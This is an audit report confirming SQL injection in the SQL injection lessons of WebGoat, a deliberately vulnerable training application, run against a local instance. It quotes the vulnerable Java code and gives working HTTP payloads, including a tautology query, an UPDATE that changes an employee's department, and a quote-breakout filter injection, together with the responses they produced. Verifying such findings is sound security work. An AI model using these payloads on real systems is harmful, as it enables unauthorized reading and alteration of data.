# H1 Audit — SQL injection in WebGoat `lessons/sqlinjection`

**Hypothesis:** SQL injection lesson endpoints build queries via `Statement.createStatement` and string concatenation of user-supplied filters (e.g. SqlInjectionLesson2/3), allowing injected SQL to alter query results.

**Auditor method:** Independent source review under `targets/webgoat/` + live manual HTTP against `http://localhost:8280/WebGoat`. No verifier evidence consulted. No WebGoat hint/solution panels used.

**Verdict:** `audited-confirmed`

---

## Source (independent)

### `SqlInjectionLesson2` — full user-controlled query via `createStatement`

`targets/webgoat/src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson2.java`

- Endpoint: `POST /SqlInjection/attack2`, param `query`
- `Statement statement = connection.createStatement(...)`
- `ResultSet results = statement.executeQuery(query);` — no prepared statement; attacker SQL runs as-is

### `SqlInjectionLesson3` — full user-controlled UPDATE via `createStatement`

`.../SqlInjectionLesson3.java`

- Endpoint: `POST /SqlInjection/attack3`, param `query`
- `statement.executeUpdate(query);` then checks whether Tobi Barnett’s department became `Sales`

### `SqlInjectionLesson5a` — classic filter concatenation (same lesson area)

`.../SqlInjectionLesson5a.java`

- Endpoint: `POST /SqlInjection/assignment5a`
- Builds:  
  `SELECT * FROM user_data WHERE first_name = 'John' and last_name = '" + accountName + "'"`  
  with `accountName = account + " " + operator + " " + injection`, executed via `createStatement().executeQuery(query)`

---

## Live reproduction

**Auth:** Registered user `audith170449` via `POST /WebGoat/register.mvc`, session cookie `JSESSIONID` used for subsequent requests.

### A. Lesson2 — attacker SQL alters SELECT results

**Independent payload** (tautology / OR expansion so a non-matching dept filter still returns Marketing rows):

```http
POST /WebGoat/SqlInjection/attack2
Content-Type: application/x-www-form-urlencoded

query=SELECT * FROM employees WHERE department='NoSuchDept' OR department='Marketing'
```

**Observed (200):**

- `lessonCompleted: true`
- `feedback: "You have succeeded!"`
- Output table included John Smith, Marketing (`USERID` 37648)
- Echoed query in positive feedback span — confirms server executed the exact attacker SQL

Earlier equivalent:  
`SELECT * FROM employees WHERE department='DoesNotExist' OR '1'='1' AND department='Marketing'` also returned `lessonCompleted: true` with Marketing rows.

**Success criterion met:** User-supplied SQL is executed through `Statement` and changes which rows are returned (vs a closed `department='NoSuchDept'` predicate alone).

### B. Lesson3 — attacker SQL mutates data

**Independent payload:**

```http
POST /WebGoat/SqlInjection/attack3
Content-Type: application/x-www-form-urlencoded

query=UPDATE employees SET department='Sales' WHERE last_name='Barnett'
```

**Observed (200):**

- `lessonCompleted: true`
- Output table: Tobi Barnett, department `Sales` (was Development in seed data)
- Confirms `executeUpdate` ran untrusted SQL and altered `employees`

A follow-up `UPDATE ... SET department='Marketing' WHERE last_name='Smith'` also executed and allowed Lesson2 re-verification after prior data mutation.

### C. Lesson5a — classic string-concat filter injection

**Control (no breakout):** `account=Smith&operator=or&injection=1=2`  
→ query became `... last_name = 'Smith or 1=2'` → no rows, `lessonCompleted: false`

**Independent injection payload:**

```http
POST /WebGoat/SqlInjection/assignment5a
Content-Type: application/x-www-form-urlencoded

account=x'&operator=OR&injection='1'='1
```

Built SQL (reflected in response):  
`SELECT * FROM user_data WHERE first_name = 'John' and last_name = 'x' OR '1'='1'`

**Observed (200):**

- `lessonCompleted: true`
- Feedback listed many `user_data` rows (Joe Snow, John Smith, Jane Plane, Mr Goat, etc.) — far beyond a single last-name match
- Response included the concatenated query string

**Success criterion met:** Quote breakout in the concatenated filter changes predicate semantics and returns unauthorized extra rows.

---

## Conclusion

Independently reproduced SQL injection in the WebGoat SQL Injection lesson area:

1. **Lesson2/3** run fully attacker-controlled SQL via `createStatement` (`executeQuery` / `executeUpdate`).
2. **Lesson5a** concatenates user input into a WHERE filter and executes it the same way.

Impact: arbitrary SELECT/UPDATE of lesson DB data from an authenticated session; results and row sets are attacker-controlled. Finding is real.
